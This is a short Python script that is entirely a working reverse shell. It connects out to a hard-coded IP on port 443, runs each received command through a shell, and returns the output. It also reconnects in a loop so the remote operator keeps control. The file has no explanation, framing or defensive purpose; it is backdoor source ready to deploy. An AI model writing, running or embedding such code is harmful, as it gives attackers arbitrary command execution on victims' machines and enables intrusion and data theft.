import socket 
import time
import subprocess
import os

IP = "192.xx.xxx.xxx"
PORT = 443

def connect(IP , PORT):
	try:
		c = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
		c.connect((IP,PORT))
		return c
	except Exception as e:

		print(f'Connection Error: {e}')

def listen(c):
	try:
		while True:
			data = c.recv(1024).decode().strip()
			if data == "/exit":
				return
			else:
				cmd(c, data)
	except Exception as e:
		print(f'Listen function Error: {e}')

def cmd(c, data):
	try:
		if data.startswith("cd "):
			os.chdir(data[3:].strip())
			return
		p = subprocess.Popen(
			data ,
			shell=True ,
			stdin= subprocess.PIPE , 
			stderr=subprocess.PIPE ,
			stdout=subprocess.PIPE
)
		c.send(
			p.stdout.read() + p.stderr.read() +b"\n"
	)
	except Exception as e:
		print(f'CMD function error: {e}')
if __name__ == "__main__":
	try:
		while True:
			client = connect(IP, PORT)
			if client:
				listen(client)
			else:
				time.sleep(0.5)
	except KeyboardInterrupt:
		print('program interromped by the host')	

	except Exception as error:
		print(f'Main connection {error}')